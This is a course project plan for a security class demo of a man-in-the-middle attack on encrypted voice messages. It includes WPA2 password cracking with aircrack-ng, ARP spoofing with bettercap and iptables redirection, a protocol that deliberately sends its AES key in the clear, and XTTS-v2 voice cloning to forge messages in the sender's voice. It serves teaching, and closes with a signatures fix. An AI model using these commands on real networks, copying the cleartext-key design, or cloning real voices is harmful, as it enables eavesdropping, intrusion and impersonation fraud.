# CS401 Project — Secure Voice Transmission & Man-in-the-Middle Attack

**Course:** Computer Security (CS401), MSA University — Fall 2026
**Scenario:** A sender records a voice message, encrypts it with **AES**, and sends it
over a WiFi network to a receiver. A **man-in-the-middle (MITM)** on the same network
intercepts the traffic, decrypts it, uses an **AI voice-cloning model (XTTS-v2)** to
fabricate a new message in the sender's voice, re-encrypts it with the stolen key, and
forwards it to the receiver — who plays it believing it is genuine.

---

## 1. The three devices

| Role | Device | OS | Hardware | What it runs |
|------|--------|----|----|--------------|
| **Sender** | You | Windows or Mac | mic | `peer_app.py` (GUI): record → encrypt → send |
| **MITM** | Partner | Ubuntu | GTX 1050 Ti | WiFi/ARP tools + `mitm_proxy.py` + XTTS-v2 (GPU) |
| **Receiver** | Participant | Windows or Mac | speakers | `peer_app.py` (GUI): receive → decrypt → play |

The Sender/Receiver app is one program (`peer_app.py`) that can **both send and receive**
(full-duplex), satisfying the rubric's "two directions" requirement. The attack targets
the Sender → Receiver direction.

---

## 2. Architecture

```
        ┌──────────────── Mobile Hotspot (WPA2) ────────────────┐
        │   client-to-client MUST be allowed (not isolated)      │
        └───────┬─────────────────┬──────────────────┬──────────┘
                │                 │                  │
          ┌─────▼─────┐     ┌─────▼──────┐     ┌─────▼─────┐
          │  SENDER   │     │    MITM     │     │ RECEIVER  │
          │ (Win/Mac) │     │  (Ubuntu)   │     │ (Win/Mac) │
          │ peer_app  │     │  bettercap  │     │ peer_app  │
          │           │     │ mitm_proxy  │     │           │
          │           │     │ XTTS (GPU)  │     │           │
          └───────────┘     └─────────────┘     └───────────┘

Normal path:   Sender ───────── TCP:12347 ─────────▶ Receiver
After attack:  Sender ─▶ (ARP-poisoned) ─▶ MITM proxy ─▶ Receiver
                                   │
                        decrypt → clone voice → re-encrypt
```

**Why the attack works:** the Sender sends the AES key in the message header (in the
clear). ARP spoofing routes the traffic through the MITM, who reads the key and controls
everything. This is the deliberate vulnerability the project demonstrates.

---

## 3. Wire protocol (`protocol.py`)

A fixed binary header followed by the encrypted audio. The MITM parses this to steal the
key and rebuild the message.

```
HEADER (57 bytes, all sent in the clear):
  magic        4 bytes   b"VOIC"
  version      1 byte    0x01
  aes_key     32 bytes   AES-256 key          ← the vulnerability
  nonce       12 bytes   AES-GCM nonce
  payload_len  8 bytes   big-endian uint64

PAYLOAD:
  ciphertext  payload_len bytes   AES-GCM(audio_wav)
  tag         16 bytes            GCM authentication tag
```

**Audio format:** WAV, PCM 16-bit, mono, 16 kHz (XTTS-friendly, ~2 MB per minute).

---

## 4. Repository structure

```
Project/
├── crypto_core.py           # AES-GCM encrypt/decrypt + key/nonce gen  (SHARED)
├── protocol.py              # pack/unpack the wire header              (SHARED)
├── peer_app.py              # Sender/Receiver UI (Streamlit + raw TCP)  (any OS)
├── mitm/
│   ├── mitm_proxy.py        # transparent proxy: passive + active attack
│   ├── voice_clone.py       # XTTS-v2 wrapper (GPU)
│   └── attack_setup.sh      # bettercap + iptables one-shot helper
├── tests/
│   ├── test_crypto_core.py  # ≥5 unit tests
│   └── test_integration.py  # full send→receive over loopback
├── docker/
│   ├── Dockerfile.peer      # Streamlit app (runs on Win/Mac/Linux)
│   ├── Dockerfile.mitm      # CUDA + torch + XTTS + proxy
│   └── compose.yaml
├── requirements-peer.txt    # streamlit, pycryptodome
├── requirements-mitm.txt    # pycryptodome, coqui-tts, torch, scapy
└── PROJECT_PLAN.md          # this file
```

`crypto_core.py` and `protocol.py` are shared by every device — the MITM uses the exact
same crypto to re-encrypt its fake message.

---

## 5. What each device implements

### 5.1 Sender / Receiver — `peer_app.py` (Streamlit, any OS)
Streamlit is a **web UI**: the app runs a small local server and you use it from the
browser. Audio is captured and played **in the browser**, not through the host OS — which
is exactly why this can be containerized even on Windows/Mac (see §6).
- **Record:** `st.audio_input()` records from the mic (browser `getUserMedia`) → WAV bytes.
- **Encrypt:** `crypto_core.encrypt(wav_bytes)` → AES-GCM (key + nonce + ciphertext + tag).
- **Send:** `protocol.pack()` builds the header; a plain Python TCP client socket sends it
  to `receiver_ip:12347`. The transport stays **raw TCP** so the MITM attack is unchanged.
- **Receive:** a background listener thread — created once via `@st.cache_resource` so it
  survives Streamlit's reruns — binds `0.0.0.0:12347`, decrypts incoming messages, and
  stores them in a shared list.
- **Play:** the UI lists received messages and plays each with `st.audio()`.
- Both devices run the **same** app → full-duplex / two directions.
> Open the app at **`http://localhost:8501`** — browsers grant mic access on `localhost`
> even over plain http. The background-listener-via-`@st.cache_resource` pattern is the
> one tricky part of using Streamlit here; everything else is standard.

### 5.2 MITM — Ubuntu (built-in WiFi, no adapter needed)

**Host tools (apt — run on the host, not in Docker):**
- `bettercap` — ARP spoofing to get in the middle (works on built-in WiFi, no monitor mode).
- `aircrack-ng` — the WiFi-password-crack demonstration (crack is CPU-only, no adapter).
- `iptables`, `dsniff`, `net-tools`.

**Python (in Docker, GPU):**
- `mitm_proxy.py` — listens on `:8888`, receives the redirected TCP stream, parses the
  header (**steals the key**), decrypts the audio.
  - **Passive mode:** save + play the real audio, forward it unchanged → eavesdropping.
  - **Active mode:** send real audio to `voice_clone`, get a fake message in the sender's
    voice, re-encrypt with the stolen key, forward to the real receiver.
- `voice_clone.py` — XTTS-v2 on the GPU: reference clip (the intercepted voice) + fake
  text → WAV in the sender's voice. ~6–30 s of reference is enough; your 1-minute clip is
  plenty.

---

## 6. Containerization strategy

Because the Streamlit app does audio **in the browser** (not through host mic/speaker
devices), the earlier Docker-audio limitation disappears: **all three devices can run in
Docker**. Each container just serves a port you reach from the host.

### 6.1 Sender / Receiver — `docker/Dockerfile.peer` (Windows/Mac/Linux)
```dockerfile
FROM python:3.11-slim
WORKDIR /app
COPY requirements-peer.txt .
RUN pip install --no-cache-dir -r requirements-peer.txt
COPY crypto_core.py protocol.py peer_app.py ./
EXPOSE 8501 12347
CMD ["streamlit", "run", "peer_app.py", \
     "--server.port=8501", "--server.address=0.0.0.0"]
```
Run on each laptop (Docker Desktop on Win/Mac, Docker Engine on Linux):
```bash
docker build -t peer -f docker/Dockerfile.peer .
docker run --rm -p 8501:8501 -p 12347:12347 peer
# then open http://localhost:8501 in the browser
```
- `8501` = the Streamlit UI (open in the browser; mic works because it's `localhost`).
- `12347` = the raw TCP port the other peer connects to; publishing it makes this laptop
  reachable from the hotspot LAN.
- No GPU and no audio-device passthrough needed — the browser handles mic/speakers.
> Fallback without Docker: `pip install -r requirements-peer.txt` then
> `streamlit run peer_app.py`.

### 6.2 MITM (Ubuntu) — Docker for the GPU + proxy

`docker/Dockerfile.mitm`:
```dockerfile
FROM pytorch/pytorch:2.3.1-cuda11.8-cudnn8-runtime
RUN apt-get update && apt-get install -y ffmpeg libsndfile1 && rm -rf /var/lib/apt/lists/*
WORKDIR /app
COPY requirements-mitm.txt .
RUN pip install --no-cache-dir -r requirements-mitm.txt
COPY crypto_core.py protocol.py ./
COPY mitm/ ./mitm/
CMD ["python", "mitm/mitm_proxy.py"]
```

`docker/compose.yaml`:
```yaml
services:
  mitm:
    build: { context: .., dockerfile: docker/Dockerfile.mitm }
    network_mode: host          # see the LAN directly
    cap_add: [NET_ADMIN, NET_RAW]
    deploy:
      resources:
        reservations:
          devices: [{ driver: nvidia, count: 1, capabilities: [gpu] }]
    volumes: [ "./loot:/app/loot" ]   # captured + fake audio lands here
```

Run with:
```bash
# one-time: install NVIDIA Container Toolkit so Docker sees the GPU
sudo apt install -y nvidia-container-toolkit && sudo systemctl restart docker
docker compose -f docker/compose.yaml up --build
```
> `bettercap`, `aircrack-ng`, and `iptables` run **on the host**, not in the container —
> network manipulation is cleaner there. The container only runs the proxy + XTTS.
> If GPU-in-Docker is troublesome, run the proxy directly on the host in a Python 3.11
> venv instead (`pip install -r requirements-mitm.txt`).

---

## 7. Installation summary

| Device | Install |
|--------|---------|
| Sender (Win/Mac) | `docker run -p 8501:8501 -p 12347:12347 peer` → open http://localhost:8501. (Or `pip install -r requirements-peer.txt && streamlit run peer_app.py`.) |
| Receiver (Win/Mac) | Same image / command. |
| MITM (Ubuntu) | `sudo apt install bettercap aircrack-ng dsniff iptables net-tools` on host; `docker compose up` for the proxy+XTTS. |

---

## 8. ⚠️ Mobile-hotspot prerequisite (do this FIRST)

Phone hotspots often **isolate clients** from each other. If yours does, the Sender can't
reach the Receiver at all and the whole project fails — the attack is not the issue.

**10-second test:** connect the Sender and Receiver to the hotspot, find their IPs
(`ipconfig` on Windows / `ip a` on Mac-Linux), and ping across:
```bash
ping <receiver-ip>     # run from the sender
```
- **Reply received** → client-to-client is allowed → everything (app + ARP spoof) works. ✅
- **No reply / timeout** → the hotspot isolates clients. Switch to a **home WiFi router**
  or make the **Ubuntu laptop itself the hotspot** (`nmcli device wifi hotspot ifname
  wlan0 ssid DemoNet password weakpass123`), where you control isolation. ❌

Keep the hotspot password a **weak dictionary word** (e.g. in `rockyou.txt`) so the
cracking demo succeeds.

---

## 9. 🎬 Demo walkthrough (runbook)

### Phase 0 — Setup (before the audience)
1. Turn on the hotspot (weak WPA2 password). Connect all three laptops.
2. Run the **ping test** (§8). Record each device's IP.
3. Start the Receiver app; start the Sender app.
4. On the MITM, `docker compose up` (proxy + XTTS ready).

### Phase 1 — WiFi break-in demo (rubric: active hacking)
The crack itself needs no adapter. Capture a handshake with the built-in card if it
supports monitor mode; otherwise crack a pre-captured `.cap`.
```bash
# optional capture (if built-in monitor mode works):
sudo airmon-ng start wlan0
sudo airodump-ng -c <ch> --bssid <AP_MAC> -w cap wlan0mon   # have a device reconnect
# crack (no adapter needed):
aircrack-ng cap-01.cap -w /usr/share/wordlists/rockyou.txt
```
→ reveals the weak hotspot password = "attacker gained network access."

### Phase 2 — Get in the middle (ARP spoofing, built-in WiFi)
```bash
sudo sysctl -w net.ipv4.ip_forward=1
sudo iptables -t nat -A PREROUTING -p tcp --dport 12347 -j REDIRECT --to-port 8888
sudo bettercap -iface wlan0 -eval \
  "set arp.spoof.targets <sender-ip>,<receiver-ip>; arp.spoof on; net.sniff on"
```
(`mitm/attack_setup.sh` will wrap these three commands.)

### Phase 3 — Passive attack (rubric: passive hacking)
- Proxy starts in **passive** mode.
- Sender records ≥1 min → Send.
- MITM console prints `captured AES key`, decrypts, saves + plays `loot/real.wav`.
- Receiver still receives the genuine message.
- **Shows:** full eavesdropping — attacker hears the private message.

### Phase 4 — Active attack (rubric: active hacking, the headline)
- Switch proxy to **active** mode (toggle / flag).
- Sender sends a real message.
- MITM: decrypt → XTTS clones the sender's voice saying attacker-chosen text →
  re-encrypt with the stolen key → forward.
- Receiver decrypts and plays a **fabricated message in the sender's voice**, believing
  it is real.
- **Shows:** complete impersonation — integrity and authenticity destroyed.

### Phase 5 — The lesson (for slides + paper)
Once the symmetric key is stolen, AES still keeps the data *confidential from outsiders*
but provides **no proof of who sent it**. The fix (future work): **RSA digital
signatures** / per-sender identity keys, so a stolen AES key can't forge the sender —
the receiver would detect the MITM's message as unsigned/invalid.

---

## 10. Rubric mapping

| Rubric item | Covered by |
|-------------|-----------|
| Cryptography model | AES-GCM in `crypto_core.py` |
| GUI | `peer_app.py` (Tkinter) |
| Unit tests (≥5 cases) | `tests/test_crypto_core.py` |
| Integration test | `tests/test_integration.py` (send→receive loopback) |
| User acceptance test, 3 laptops, ≥1 min voice, two directions | full-duplex `peer_app.py` on the hotspot |
| Passive hacking | Phase 3 (sniff + decrypt + save) |
| Active hacking | Phase 4 (voice clone + re-encrypt + forward) |
| IEEE paper + slides | written from this plan + demo results |

---

## 11. Build order (what we code next)

1. `crypto_core.py` + `tests/test_crypto_core.py`  ← **start here** (foundation, no hardware)
2. `protocol.py`
3. `peer_app.py` (GUI, record/send/receive/play) + `tests/test_integration.py`
4. `mitm/voice_clone.py` (XTTS wrapper)
5. `mitm/mitm_proxy.py` + `mitm/attack_setup.sh`
6. `docker/` files + PyInstaller packaging
7. IEEE paper + slides from the results
```

